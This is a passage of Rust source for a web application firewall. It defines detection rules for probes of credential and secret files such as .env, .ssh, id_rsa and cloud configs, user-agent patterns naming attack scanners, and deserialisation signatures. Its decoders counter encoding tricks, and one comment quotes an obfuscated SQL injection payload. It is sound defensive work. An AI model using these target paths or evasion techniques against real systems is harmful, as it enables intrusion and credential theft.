    // Version control / source leakage
    RuleDef::path("PQW-PROBE-001", Severity::Medium, r"(?i)(^|/)\.git(/|$)"),
    RuleDef::path("PQW-PROBE-002", Severity::Medium, r"(?i)(^|/)\.svn(/|$)"),
    RuleDef::path("PQW-PROBE-003", Severity::Medium, r"(?i)(^|/)\.hg(/|$)"),
    RuleDef::path("PQW-PROBE-004", Severity::Medium, r"(?i)(^|/)\.bzr(/|$)"),
    RuleDef::path("PQW-PROBE-005", Severity::High,   r"(?i)(^|/)\.git-credentials$"),
    // Environment / secrets
    RuleDef::path("PQW-PROBE-010", Severity::High,   r"(?i)(^|/)\.env($|[\./])"),
    RuleDef::path("PQW-PROBE-011", Severity::High,
        r"(?i)(^|/)\.env\.(local|production|staging|dev|test|example)$"),
    RuleDef::path("PQW-PROBE-012", Severity::Medium, r"(?i)(^|/)\.npmrc$"),
    RuleDef::path("PQW-PROBE-013", Severity::High,   r"(?i)(^|/)secrets\.(yml|yaml|json)$"),
    // Cloud provider credentials / metadata
    RuleDef::path("PQW-PROBE-020", Severity::High,   r"(?i)(^|/)\.aws(/|$)"),
    RuleDef::path("PQW-PROBE-021", Severity::High,   r"(?i)(^|/)\.gcloud(/|$)"),
    RuleDef::path("PQW-PROBE-022", Severity::Medium, r"(?i)(^|/)\.dockerenv$"),
    // Infrastructure-as-code state / config
    RuleDef::path("PQW-PROBE-030", Severity::High,   r"(?i)(^|/)terraform\.tfstate"),
    RuleDef::path("PQW-PROBE-031", Severity::Medium, r"(?i)(^|/)\.terraform(/|$)"),
    RuleDef::path("PQW-PROBE-032", Severity::Medium, r"(?i)(^|/)docker-compose\.(yml|yaml)$"),
    RuleDef::path("PQW-PROBE-033", Severity::Medium, r"(?i)(^|/)Dockerfile$"),
    RuleDef::path("PQW-PROBE-034", Severity::Medium, r"(?i)(^|/)kubernetes\.(yml|yaml)$"),
    RuleDef::path("PQW-PROBE-035", Severity::Medium, r"(?i)(^|/)k8s\.(yml|yaml)$"),
    // WordPress / common CMS probes
    RuleDef::path("PQW-PROBE-040", Severity::Medium, r"(?i)(^|/)wp-login\.php$"),
    RuleDef::path("PQW-PROBE-041", Severity::Medium, r"(?i)(^|/)wp-admin(/|$)"),
    RuleDef::path("PQW-PROBE-042", Severity::Medium, r"(?i)(^|/)xmlrpc\.php$"),
    RuleDef::path("PQW-PROBE-043", Severity::High,   r"(?i)(^|/)wp-config\.php$"),
    RuleDef::path("PQW-PROBE-044", Severity::Medium, r"(?i)(^|/)wp-content/(plugins|themes)/.*\.php$"),
    // Database / backup files
    RuleDef::path("PQW-PROBE-050", Severity::High,   r"(?i)(^|/)database\.yml$"),
    RuleDef::path("PQW-PROBE-051", Severity::Medium, r"(?i)\.(sql|bak|backup|dump|tar\.gz|tgz|zip)$"),
    RuleDef::path("PQW-PROBE-052", Severity::High,   r"(?i)(^|/)dump\.rdb$"),
    // Web server config
    RuleDef::path("PQW-PROBE-060", Severity::Medium, r"(?i)(^|/)\.htaccess$"),
    RuleDef::path("PQW-PROBE-061", Severity::High,   r"(?i)(^|/)\.htpasswd$"),
    RuleDef::path("PQW-PROBE-062", Severity::Medium, r"(?i)(^|/)server-status(/|$)"),
    RuleDef::path("PQW-PROBE-063", Severity::Medium, r"(?i)(^|/)server-info(/|$)"),
    RuleDef::path("PQW-PROBE-064", Severity::Medium, r"(?i)(^|/)web\.config$"),
    RuleDef::path("PQW-PROBE-065", Severity::Medium, r"(?i)(^|/)cgi-bin/"),
    // SSH / credentials
    RuleDef::path("PQW-PROBE-070", Severity::High,   r"(?i)(^|/)\.ssh(/|$)"),
    RuleDef::path("PQW-PROBE-071", Severity::High,   r"(?i)(^|/)id_rsa$"),
    RuleDef::path("PQW-PROBE-072", Severity::High,   r"(?i)(^|/)id_ed25519$"),
    // Admin panels and framework debug surfaces
    RuleDef::path("PQW-PROBE-080", Severity::Medium, r"(?i)(^|/)(phpmyadmin|pma)(/|$)"),
    RuleDef::path("PQW-PROBE-081", Severity::Medium, r"(?i)(^|/)adminer\.php$"),
    RuleDef::path("PQW-PROBE-082", Severity::Medium, r"(?i)(^|/)actuator(/|$)"),
    RuleDef::path("PQW-PROBE-083", Severity::Medium, r"(?i)(^|/)_profiler(/|$)"),
    RuleDef::path("PQW-PROBE-084", Severity::Medium, r"(?i)(^|/)telescope/requests"),
    RuleDef::path("PQW-PROBE-085", Severity::Medium, r"(?i)(^|/)solr/"),
    RuleDef::path("PQW-PROBE-086", Severity::Medium, r"(?i)(^|/)(phpinfo|info)\.php$"),
    // Filesystem and editor artifacts
    RuleDef::path("PQW-PROBE-090", Severity::Medium, r"(?i)(^|/)\.DS_Store$"),
    RuleDef::path("PQW-PROBE-091", Severity::Medium, r"(?i)(^|/)\.(vscode|idea)(/|$)"),
    // Config dumps
    RuleDef::path("PQW-PROBE-100", Severity::Medium, r"(?i)(^|/)config\.(php|yml|yaml|json|ini|xml)$"),
    RuleDef::path("PQW-PROBE-101", Severity::Medium, r"(?i)(^|/)settings\.(php|yml|yaml|json|ini)$"),
    RuleDef::path("PQW-PROBE-102", Severity::Medium, r"(?i)(^|/)appsettings(\.[A-Za-z]+)?\.json$"),
    // Package manager manifests
    RuleDef::path("PQW-PROBE-110", Severity::Medium, r"(?i)(^|/)composer\.(json|lock)$"),
    RuleDef::path("PQW-PROBE-111", Severity::Medium, r"(?i)(^|/)package(-lock)?\.json$"),
    RuleDef::path("PQW-PROBE-112", Severity::Medium, r"(?i)(^|/)yarn\.lock$"),
    // CI/CD pipeline files
    RuleDef::path("PQW-PROBE-120", Severity::Medium, r"(?i)(^|/)\.github(/|$)"),
    RuleDef::path("PQW-PROBE-121", Severity::Medium, r"(?i)(^|/)\.gitlab-ci\.yml$"),
    RuleDef::path("PQW-PROBE-122", Severity::Medium, r"(?i)(^|/)Jenkinsfile$"),
    RuleDef::path("PQW-PROBE-123", Severity::Medium, r"(?i)(^|/)\.(travis\.yml|circleci)(/|$)?"),
    // Deployment manifests
    RuleDef::path("PQW-PROBE-124", Severity::Medium, r"(?i)(^|/)(railway\.(json|toml)|fly\.toml|render\.yaml)$"),
    // AI and automation platforms: their APIs, and the configs that hold their keys
    // n8n's REST API (workflows, the credentials it holds, executions)
    RuleDef::path("PQW-PROBE-130", Severity::Medium, r"(?i)^/(api/v1|rest)/(workflows|credentials|executions)(/|$)"),
    // Langflow's flows; Flowise's chatflows and API keys
    RuleDef::path("PQW-PROBE-131", Severity::Medium, r"(?i)^/api/v1/(flows|chatflows|apikey)(/|$)"),
    // Dify's console API
    RuleDef::path("PQW-PROBE-132", Severity::Medium, r"(?i)^/console/api(/|$)"),
    // Model Context Protocol server configs (mcp.json, .mcp.json, Claude Desktop's)
    RuleDef::path("PQW-PROBE-133", Severity::Medium, r"(?i)(^|/)(\.?mcp|claude_desktop_config)\.json$"),
];

/// Known malicious scanner/bot user-agents — matched against the User-Agent
/// header only.
///
/// These strings appear in automated security tools and are never sent by
/// browsers. Matching against UA specifically (rather than folding them into the
/// payload set) avoids false positives from a UA-shaped string appearing in a
/// referer or cookie.
#[rustfmt::skip]
const UA_RULES: &[RuleDef] = &[
    // Security scanners — exact tool names
    RuleDef::ua("PQW-BOT-001", Severity::High, r"(?i)\bsqlmap\b"),
    RuleDef::ua("PQW-BOT-002", Severity::High, r"(?i)\bnikto\b"),
    RuleDef::ua("PQW-BOT-003", Severity::High, r"(?i)\bmasscan(-ng)?\b"),
    RuleDef::ua("PQW-BOT-004", Severity::High, r"(?i)\bnmap\b"),
    RuleDef::ua("PQW-BOT-005", Severity::High, r"(?i)\bnuclei\b"),
    RuleDef::ua("PQW-BOT-006", Severity::High, r"(?i)\bzgrab\b"),
    RuleDef::ua("PQW-BOT-007", Severity::High, r"(?i)\bshodan\b"),
    RuleDef::ua("PQW-BOT-008", Severity::High, r"(?i)\bburp\s*suite\b|\bburpsuite\b"),
    RuleDef::ua("PQW-BOT-009", Severity::High, r"(?i)\bdirbuster\b"),
    RuleDef::ua("PQW-BOT-010", Severity::High, r"(?i)\bgobuster\b"),
    RuleDef::ua("PQW-BOT-011", Severity::High, r"(?i)\bferoxbuster\b"),
    RuleDef::ua("PQW-BOT-012", Severity::High, r"(?i)\bffuf\b"),
    RuleDef::ua("PQW-BOT-013", Severity::High, r"(?i)\bwfuzz\b"),
    RuleDef::ua("PQW-BOT-014", Severity::High, r"(?i)\bhavij\b"),
    RuleDef::ua("PQW-BOT-015", Severity::High, r"(?i)\bmetasploit\b"),
    RuleDef::ua("PQW-BOT-016", Severity::High, r"(?i)\bw3af\b"),
    RuleDef::ua("PQW-BOT-017", Severity::High, r"(?i)\bOpenVAS\b"),
    RuleDef::ua("PQW-BOT-018", Severity::High, r"(?i)\bNessus\b"),
    RuleDef::ua("PQW-BOT-019", Severity::High, r"(?i)\bAcunetix\b"),
    RuleDef::ua("PQW-BOT-020", Severity::High, r"(?i)\bAppScan\b"),
    RuleDef::ua("PQW-BOT-021", Severity::High, r"(?i)\bwpscan\b"),
    RuleDef::ua("PQW-BOT-022", Severity::High, r"(?i)\bjoomscan\b"),
    RuleDef::ua("PQW-BOT-023", Severity::High, r"(?i)\bZmEu\b"),
    RuleDef::ua("PQW-BOT-024", Severity::High, r"(?i)\b(thc-)?hydra\b"),
    RuleDef::ua("PQW-BOT-025", Severity::High, r"(?i)\bmedusa\b"),
    RuleDef::ua("PQW-BOT-026", Severity::High, r"(?i)\bjohn\b.*\bpassword\b"),
    // Added: tools that post-date the original list
    RuleDef::ua("PQW-BOT-027", Severity::High, r"(?i)\b(zaproxy|OWASP\s*ZAP)\b"),
    RuleDef::ua("PQW-BOT-028", Severity::High, r"(?i)\bdirsearch\b"),
    RuleDef::ua("PQW-BOT-029", Severity::High, r"(?i)\bxsstrike\b"),
    RuleDef::ua("PQW-BOT-030", Severity::High, r"(?i)\bcommix\b"),
    RuleDef::ua("PQW-BOT-031", Severity::High, r"(?i)\barachni\b"),
    RuleDef::ua("PQW-BOT-032", Severity::High, r"(?i)\bskipfish\b"),
    RuleDef::ua("PQW-BOT-033", Severity::High, r"(?i)\bwhatweb\b"),
    RuleDef::ua("PQW-BOT-034", Severity::High, r"(?i)\bnetsparker\b"),
    RuleDef::ua("PQW-BOT-035", Severity::High, r"(?i)\bqualys\b"),
    RuleDef::ua("PQW-BOT-036", Severity::High, r"(?i)\bcensys\b"),
    RuleDef::ua("PQW-BOT-037", Severity::High, r"(?i)\b(katana|subfinder|httpx)/"),
    RuleDef::ua("PQW-BOT-038", Severity::High, r"(?i)\bevilginx\b"),
    // Scripted HTTP clients and crawlers
    RuleDef::ua("PQW-BOT-050", Severity::High, r"(?i)\bhtttrack\b|\bhttrack\b"),
    RuleDef::ua("PQW-BOT-051", Severity::High, r"(?i)\bscrapy\b"),
    RuleDef::ua("PQW-BOT-052", Severity::High, r"(?i)\blibwww-perl\b"),
    RuleDef::ua("PQW-BOT-053", Severity::High, r"(?i)\bperl\b.*\blibwww\b"),
    RuleDef::ua("PQW-BOT-054", Severity::High, r"(?i)\bpython-urllib/[0-9]"),
    RuleDef::ua("PQW-BOT-055", Severity::High, r"(?i)\bpython-requests/[0-9]"),
    RuleDef::ua("PQW-BOT-056", Severity::High, r"(?i)\bGo-http-client/[0-9]"),
    RuleDef::ua("PQW-BOT-057", Severity::High, r"(?i)^curl/[0-9]"),
    RuleDef::ua("PQW-BOT-058", Severity::High, r"(?i)^Wget/[0-9]"),
    RuleDef::ua("PQW-BOT-059", Severity::High, r"(?i)^Java/[0-9]"),
    // Headless browsers and drivers
    RuleDef::ua("PQW-BOT-070", Severity::High, r"(?i)\bHeadlessChrome\b"),
    RuleDef::ua("PQW-BOT-071", Severity::High, r"(?i)\bPhantomJS\b"),
    RuleDef::ua("PQW-BOT-072", Severity::High, r"(?i)\bSlimerJS\b"),
    RuleDef::ua("PQW-BOT-073", Severity::High, r"(?i)\bCasperJS\b"),
    RuleDef::ua("PQW-BOT-074", Severity::High, r"(?i)\bselenium\b"),
    RuleDef::ua("PQW-BOT-075", Severity::High, r"(?i)\bwebdriver\b"),
    RuleDef::ua("PQW-BOT-076", Severity::High, r"(?i)\bplaywright\b"),
    RuleDef::ua("PQW-BOT-077", Severity::High, r"(?i)\bpuppeteer\b"),
];

/// Byte-signature rules for request bodies that are not valid UTF-8.
///
/// The regex engine works on `&str`; a Java serialised object is binary, so the
/// `\xac\xed\x00\x05` header could never match a decoded body no matter how the
/// decoding was done. These run against the raw bytes instead.
const BYTE_SIGNATURES: &[(&str, Severity, &[u8])] = &[
    // Java object serialisation stream header: STREAM_MAGIC + STREAM_VERSION
    (
        "PQW-DESER-100",
        Severity::Critical,
        &[0xAC, 0xED, 0x00, 0x05],
    ),
    // Python pickle protocol 2+ opcode sequence: PROTO <n> ... STOP
    ("PQW-DESER-101", Severity::High, &[0x80, 0x04, 0x95]),
    ("PQW-DESER-102", Severity::High, &[0x80, 0x02, 0x63]),
];

/// Structural (non-regex) request anomalies. Identifiers are reserved here so
/// they participate in exclusions and metrics like any other rule.
const ANOMALY_RULES: &[(&str, Severity, &str)] = &[
    (
        "PQW-ANOM-001",
        Severity::Critical,
        "conflicting Content-Length headers",
    ),
    (
        "PQW-ANOM-002",
        Severity::Critical,
        "Content-Length with Transfer-Encoding",
    ),
    (
        "PQW-ANOM-003",
        Severity::High,
        "malformed Transfer-Encoding value",
    ),
    (
        "PQW-ANOM-004",
        Severity::High,
        "control character in header value",
    ),
    ("PQW-ANOM-005", Severity::Medium, "diagnostic HTTP method"),
    ("PQW-ANOM-006", Severity::Medium, "excessive header count"),
    ("PQW-ANOM-007", Severity::High, "malformed Host header"),
    ("PQW-ANOM-008", Severity::Medium, "duplicate Host header"),
];

/// Rules for the presence/absence of a User-Agent, kept out of [`UA_RULES`]
/// because they are decided by inspection of the header map rather than by a
/// pattern over a value.
/// The user-agent rules that name generic programmatic HTTP clients rather
/// than attack tools: a script calling a documented API looks exactly like
/// this. A route with `allow_credentialed_clients` lets these through when the
/// request carries a credential, and one with `allow_programmatic_clients`
/// whether or not it does; scanners (PQW-BOT-001..038), scrapers and headless
/// browsers stay blocked whatever the request carries.
const PROGRAMMATIC_CLIENT_UA_RULES: &[&str] = &[
    "PQW-BOT-054", // python-urllib
    "PQW-BOT-055", // python-requests
    "PQW-BOT-056", // Go-http-client
    "PQW-BOT-057", // curl
    "PQW-BOT-058", // Wget
    "PQW-BOT-059", // Java
    "PQW-BOT-900", // no User-Agent header
    "PQW-BOT-901", // blank User-Agent
];

/// Whether a request carries an API credential: a non-empty `X-API-Key`, or
/// `Authorization: Bearer` with a token. Only presence is known here; the
/// backend decides whether it is valid.
pub fn carries_credential(headers: &HeaderMap) -> bool {
    let non_empty = |v: &axum::http::HeaderValue| v.to_str().is_ok_and(|s| !s.trim().is_empty());
    headers.get("x-api-key").is_some_and(non_empty)
        || headers
            .get(axum::http::header::AUTHORIZATION)
            .and_then(|v| v.to_str().ok())
            .and_then(|v| {
                v.get(..7)
                    .filter(|p| p.eq_ignore_ascii_case("bearer "))
                    .map(|_| &v[7..])
            })
            .is_some_and(|token| !token.trim().is_empty())
}

const UA_META_RULES: &[(&str, Severity)] = &[
    ("PQW-BOT-900", Severity::Medium), // no User-Agent header at all
    ("PQW-BOT-901", Severity::Medium), // User-Agent present but blank
];

/// Headers never scanned: content negotiation, cache validators, client hints
/// and credentials. Scanning them costs cycles on every request and buys
/// nothing — none of them reaches an interpreter, and `authorization` carries
/// opaque high-entropy tokens that only generate noise.
const HEADERS_NEVER_SCANNED: &[&str] = &[
    "accept",
    "accept-encoding",
    "accept-language",
    "accept-charset",
    "accept-datetime",
    "authorization",
    "proxy-authorization",
    "cache-control",
    "connection",
    "content-length",
    "date",
    "dnt",
    "if-match",
    "if-modified-since",
    "if-none-match",
    "if-range",
    "if-unmodified-since",
    "keep-alive",
    "pragma",
    "priority",
    "range",
    "sec-ch-ua",
    "sec-ch-ua-mobile",
    "sec-ch-ua-platform",
    "sec-fetch-dest",
    "sec-fetch-mode",
    "sec-fetch-site",
    "sec-fetch-user",
    "te",
    "upgrade-insecure-requests",
];

/// Headers exempt from SSRF rules. Proxy hop headers carry private and loopback
/// addresses by design — that is what they are for — so applying SSRF patterns
/// to them fires on every request that passed through a local reverse proxy.
const HEADERS_SSRF_EXEMPT: &[&str] = &[
    "x-forwarded-for",
    "x-forwarded-host",
    "x-forwarded-server",
    "x-real-ip",
    "x-client-ip",
    "cf-connecting-ip",
    "true-client-ip",
    "forwarded",
    "via",
];

// ============================================================================
// Decoding
// ============================================================================

/// Percent-decode repeatedly until the string stops changing or `max_passes` is
/// reached.
///
/// A single decode pass is a bypass: `%253Cscript%253E` decodes once to
/// `%3Cscript%3E`, which matches nothing, and the origin decodes it a second
/// time. Lossy decoding is deliberate — an attacker who appends invalid UTF-8
/// must not be able to make the decoded form unavailable for inspection.
fn percent_decode_iterative(input: &str, max_passes: usize) -> String {
    let mut current = input.to_string();
    for _ in 0..max_passes {
        let next = percent_decode_str(&current)
            .decode_utf8_lossy()
            .into_owned();
        if next == current {
            break;
        }
        current = next;
    }
    current
}

/// Decode HTML character references (`&#60;`, `&#x3c;`, `&lt;`).
///
/// Payloads reflected into an HTML context are frequently submitted entity-
/// encoded so the raw form never contains a `<`.
fn html_entity_decode(input: &str) -> String {
    if !input.contains('&') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let bytes = input.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] != b'&' {
            // Copy this character whole; indexing by byte would split UTF-8.
            let ch = input[i..].chars().next().unwrap_or('\u{fffd}');
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        // Bounded lookahead: the longest reference we decode is "&#x10FFFF;".
        let end = bytes
            .iter()
            .skip(i + 1)
            .take(10)
            .position(|&b| b == b';')
            .map(|p| i + 1 + p);
        let Some(end) = end else {
            out.push('&');
            i += 1;
            continue;
        };
        let body = &input[i + 1..end];
        let decoded = if let Some(hex) = body.strip_prefix("#x").or_else(|| body.strip_prefix("#X"))
        {
            u32::from_str_radix(hex, 16).ok().and_then(char::from_u32)
        } else if let Some(dec) = body.strip_prefix('#') {
            dec.parse::<u32>().ok().and_then(char::from_u32)
        } else {
            match body.to_ascii_lowercase().as_str() {
                "lt" => Some('<'),
                "gt" => Some('>'),
                "quot" => Some('"'),
                "apos" => Some('\''),
                "amp" => Some('&'),
                "colon" => Some(':'),
                "lpar" => Some('('),
                "rpar" => Some(')'),
                "sol" => Some('/'),
                "newline" => Some('\n'),
                "tab" => Some('\t'),
                _ => None,
            }
        };
        match decoded {
            Some(c) => {
                out.push(c);
                i = end + 1;
            }
            None => {
                out.push('&');
                i += 1;
            }
        }
    }
    out
}

/// Decode JSON string escapes, principally `\uXXXX`.
///
/// `scan_json_body` used to mean nothing more than "scan the body as text", so
/// `{"q":"<script>"}` passed inspection and arrived at the origin as
/// `<script>`.
fn json_unescape(input: &str) -> String {
    if !input.contains('\\') {
        return input.to_string();
    }
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(c) = chars.next() {
        if c != '\\' {
            out.push(c);
            continue;
        }
        match chars.next() {
            Some('u') => {
                let hex: String = (0..4).filter_map(|_| chars.next()).collect();
                match u32::from_str_radix(&hex, 16) {
                    Ok(cp @ 0xD800..=0xDBFF) => {
                        // High surrogate — try to pair it with the low half.
                        let mut lookahead = chars.clone();
                        let paired = (lookahead.next() == Some('\\')
                            && lookahead.next() == Some('u'))
                        .then(|| {
                            let low: String = (0..4).filter_map(|_| lookahead.next()).collect();
                            u32::from_str_radix(&low, 16).ok()
                        })
                        .flatten()
                        .filter(|lo| (0xDC00..=0xDFFF).contains(lo));
                        match paired {
                            Some(lo) => {
                                chars = lookahead;
                                let combined = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                                out.push(char::from_u32(combined).unwrap_or('\u{fffd}'));
                            }
                            None => out.push('\u{fffd}'),
                        }
                    }
                    Ok(cp) => out.push(char::from_u32(cp).unwrap_or('\u{fffd}')),
                    Err(_) => {
                        out.push('\\');
                        out.push('u');
                        out.push_str(&hex);
                    }
                }
            }
            Some('n') => out.push('\n'),
            Some('r') => out.push('\r'),
            Some('t') => out.push('\t'),
            Some('b') => out.push('\u{8}'),
            Some('f') => out.push('\u{c}'),
            Some(other) => out.push(other),
            None => out.push('\\'),
        }
    }
    out
}

/// Truncate to at most `max` bytes without splitting a UTF-8 character.
fn truncate_on_char_boundary(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut end = max;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// Every decoded form of one input that should be inspected.
///
/// The raw form is always first; the rest are added only when they differ, so a
/// header with no encoding at all costs exactly one scan.
/// Decode IIS-style `%uXXXX` escapes.
///
/// Non-standard, but IIS and a handful of application stacks accept it, so a
/// payload written `%u003cscript%u003e` reaches such a backend as `<script>`
/// while surviving ordinary percent-decoding untouched (`%u` is not valid
/// percent-encoding, so the earlier pass leaves it alone).
fn percent_u_decode(input: &str) -> String {
    if !input.contains("%u") && !input.contains("%U") {
        return input.to_string();
    }
    let bytes = input.as_bytes();
    let mut out = String::with_capacity(input.len());
    let mut i = 0;
    while i < bytes.len() {
        if (bytes[i] == b'%')
            && i + 5 < bytes.len()
            && (bytes[i + 1] | 0x20) == b'u'
            && bytes[i + 2..i + 6].iter().all(u8::is_ascii_hexdigit)
        {
            if let Some(c) = u32::from_str_radix(&input[i + 2..i + 6], 16)
                .ok()
                .and_then(char::from_u32)
            {
                out.push(c);
                i += 6;
                continue;
            }
        }
        let ch = input[i..].chars().next().unwrap_or('\u{fffd}');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Fold Unicode fullwidth Latin forms to their ASCII equivalents.
///
/// Fullwidth Latin (U+FF01..U+FF5E) renders like ASCII and several backends
/// normalise it before use, so a fullwidth `<script>` is `<script>` to them.
/// Folding it here lets the ASCII rules match without every rule having to
/// enumerate the fullwidth codepoints.
fn fold_fullwidth(input: &str) -> String {
    if input.is_ascii() {
        return input.to_string();
    }
    input
        .chars()
        .map(|c| match c {
            '\u{ff01}'..='\u{ff5e}' => char::from_u32(c as u32 - 0xFEE0).unwrap_or(c),
            '\u{3000}' => ' ', // ideographic space
            _ => c,
        })
        .collect()
}

/// SQL comments read the way MySQL reads them: an executable comment
/// (`/*!body*/`, `/*!50000body*/` with the server version the body needs)
/// becomes its body, and any other `/* ... */` becomes a space. sqlmap's
/// versionedkeywords, versionedmorekeywords, halfversionedmorekeywords and
/// space2comment tamper scripts hide keywords this way, and a pattern written
/// for the plain keyword does not see `' /*!50000oR*/ (((0x67=0x67)))-- -`
/// (2026-10-20, a POST to /admin/ that reached the application). The rules
/// then run on the text the database would execute.
fn sql_comment_normalize(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(start) = rest.find("/*") {
        out.push_str(&rest[..start]);
        let after = &rest[start + 2..];
        let Some(end) = after.find("*/") else {
            // An unterminated comment runs to the end; MySQL rejects it, so
            // keep the text as it is for the other rules
            out.push_str(&rest[start..]);
            return out;
        };
        let inner = &after[..end];
        if let Some(body) = inner.strip_prefix('!') {
            let body = body.trim_start_matches(|c: char| c.is_ascii_digit());
            out.push(' ');
            out.push_str(body);
            out.push(' ');
        } else {
            out.push(' ');
        }
        rest = &after[end + 2..];
    }
    out.push_str(rest);
    out
}

fn decode_variants(raw: &str, max_passes: usize) -> Vec<String> {
    let mut out: Vec<String> = Vec::with_capacity(4);
    out.push(raw.to_string());

    let add = |candidate: String, out: &mut Vec<String>| {
        if !candidate.is_empty() && !out.contains(&candidate) {
            out.push(candidate);
        }
    };

    let pct = percent_decode_iterative(raw, max_passes);
    add(pct.clone(), &mut out);

    if raw.contains('+') {
        add(
            percent_decode_iterative(&raw.replace('+', " "), max_passes),
            &mut out,
        );
    }
    add(html_entity_decode(&pct), &mut out);
    add(json_unescape(&pct), &mut out);
    if pct.contains('%') {
        add(percent_u_decode(&pct), &mut out);
    }
    if !pct.is_ascii() {
        add(fold_fullwidth(&pct), &mut out);
    }
    if pct.contains("/*") {
        add(sql_comment_normalize(&pct), &mut out);
        if raw.contains('+') {
            add(
                sql_comment_normalize(&percent_decode_iterative(
                    &raw.replace('+', " "),
                    max_passes,
                )),
                &mut out,
            );
        }
    }

    out
}

// ============================================================================
// Engine
// ============================================================================

/// WAF decision for a request
#[derive(Debug, Clone)]
pub enum WafVerdict {
    /// Request passes WAF checks
    Allow,
    /// Suspicious but allowed in detect mode — log only
    Detect {
        rule: String,
        severity: Severity,
        /// Accumulated anomaly score
        score: u32,
        /// How many distinct rules matched
        matched: u32,
        /// Where the reported rule matched (`path+query`, `header:<name>`, ...)
        location: String,
        /// Recorded in the audit log: false where the rule set turned
        /// auditing off for the request (CRS's `ctl:auditEngine=Off`)
        audit: bool,
    },
    /// Request blocked
    Block {
        rule: String,
        severity: Severity,
        score: u32,
        matched: u32,
        /// Where the reported rule matched (`path+query`, `header:<name>`, ...)
        location: String,
        /// Recorded in the audit log: false where the rule set turned
        /// auditing off for the request (CRS's `ctl:auditEngine=Off`)
        audit: bool,
    },
}

/// The canonical form the scanner-probe path rules also read: what the
/// listeners route and forward on, case left as sent (the rules fold it).
const PROBE_PATH_CANON: crate::path_canon::PathCanon = crate::path_canon::PathCanon {
    resolve_dot_segments: true,
    merge_slashes: true,
    lowercase: false,
};

/// Incoming request data for WAF inspection
pub struct WafRequest<'a> {
    pub method: &'a str,
    pub path: &'a str,
    pub query: &'a str,
    pub headers: &'a HeaderMap,
    /// The request body, whole: every listener reads it in full (within
    /// `security.max_request_size`, or refuses the request) before the WAF
    /// sees it. The native rules scan its first `max_body_scan_bytes`; CRS
    /// parses all of it.
    pub body: Option<&'a [u8]>,
    /// Skip bot UA pattern check (set true for routes that allow automated clients)
    pub skip_bot_ua_check: bool,
    /// The generic-client user-agent rules (`PROGRAMMATIC_CLIENT_UA_RULES`)
    /// are skipped and the rest still apply: the route admits programmatic
    /// clients (`allow_programmatic_clients`), or admits credentialed ones
    /// (`allow_credentialed_clients`) and this request carries a credential.
    pub generic_client_allowed: bool,
    /// Per-route override of `waf.mode` ("block" | "detect"). None uses the
    /// global mode. Lets one route be tuned in detect mode while the rest of
    /// the site stays blocking.
    pub mode_override: Option<&'a str>,
    /// The protocol the request arrived over, which CRS reads (HTTP/1.1 when
    /// unknown): some of its rules apply to HTTP/1 alone
    pub version: Option<http::Version>,
    /// The request's authority: CRS's Host over HTTP/2 and HTTP/3, which
    /// carry no Host header
    pub authority: Option<&'a str>,
}

/// The host a request names, without its port: its authority over HTTP/2
/// and HTTP/3, its Host header over HTTP/1.1.
fn request_host<'a>(req: &WafRequest<'a>) -> Option<&'a str> {
    let named = req.authority.or_else(|| {
        req.headers
            .get(http::header::HOST)
            .and_then(|v| v.to_str().ok())
    })?;
    // `[v6]:port`, `name:port`, or either without a port
    Some(match named.strip_prefix('[') {
        Some(v6) => v6.split_once(']').map_or(named, |(addr, _)| addr),
        None => named.rsplit_once(':').map_or(named, |(name, _)| name),
    })
}

/// A rule as compiled into the engine, addressed by its index in
/// [`WafEngine::rules`].
struct CompiledRule {
    id: String,
    category: Category,
    severity: Severity,
}

/// A `[[waf.exclusions]]` entry with its path and host patterns compiled.
struct CompiledExclusion {
    path: Regex,
    /// `None`: every host
    host: Option<Regex>,
    rules: Vec<String>,
    categories: Vec<String>,
    /// Query arguments the exclusion is scoped to; empty, the whole request
    args: Vec<String>,
}

/// Per-rule and per-verdict counters.
///
/// Held inside the engine rather than in `MetricsRegistry` because the WAF is
/// built from config inside `SecurityState`, which has no metrics handle; the
/// admin metrics endpoint reads them back through `SecurityState::waf_engine`.
#[derive(Debug)]
pub struct WafStats {
    inspected: AtomicU64,
    allowed: AtomicU64,
    blocked: AtomicU64,
    detected: AtomicU64,
    per_rule: Vec<AtomicU64>,
    /// CRS rules that scored a request CRS denied, by rule id
    crs_rules: std::sync::Mutex<std::collections::BTreeMap<String, u64>>,
}

impl WafStats {
    fn new(rule_count: usize) -> Self {
        Self {
            inspected: AtomicU64::new(0),
            allowed: AtomicU64::new(0),
            blocked: AtomicU64::new(0),
            detected: AtomicU64::new(0),
            per_rule: (0..rule_count).map(|_| AtomicU64::new(0)).collect(),
            crs_rules: std::sync::Mutex::new(std::collections::BTreeMap::new()),
        }
    }
}

/// One rule's hit count, for export.
#[derive(Debug, Clone)]
pub struct WafRuleStat {
    pub id: String,
    pub category: &'static str,
    pub severity: &'static str,
    pub hits: u64,
}

/// Point-in-time view of the WAF counters.
#[derive(Debug, Clone)]
pub struct WafStatsSnapshot {
    pub inspected: u64,
    pub allowed: u64,
    pub blocked: u64,
    pub detected: u64,
    /// Rules that have matched at least once. Rules with no hits are omitted so
    /// the metric does not carry ~250 permanently-zero series.
    pub rules: Vec<WafRuleStat>,
}

/// Compiled WAF engine
pub struct WafEngine {
    /// Metadata for every rule, in a stable order: payload, path, user-agent,
    /// user-agent presence, byte signatures, anomalies, then custom patterns.
    rules: Vec<CompiledRule>,
    /// Payload-scope patterns, and the global rule index for each set member.
    payload_set: RegexSet,
    payload_map: Vec<usize>,
    path_set: RegexSet,
    path_map: Vec<usize>,
    ua_set: RegexSet,
    ua_map: Vec<usize>,
    /// Global index of the first entry of each fixed block.
    ua_meta_base: usize,
    /// By rule index: a `PROGRAMMATIC_CLIENT_UA_RULES` rule
    programmatic_client: Vec<bool>,
    byte_sig_base: usize,
    anomaly_base: usize,
    exclusions: Vec<CompiledExclusion>,
    stats: WafStats,
    config: WafConfig,
    /// The OWASP Core Rule Set, when `[waf.crs]` runs it
    crs: Option<Arc<CrsLayer>>,
}

/// Running tally for one request.
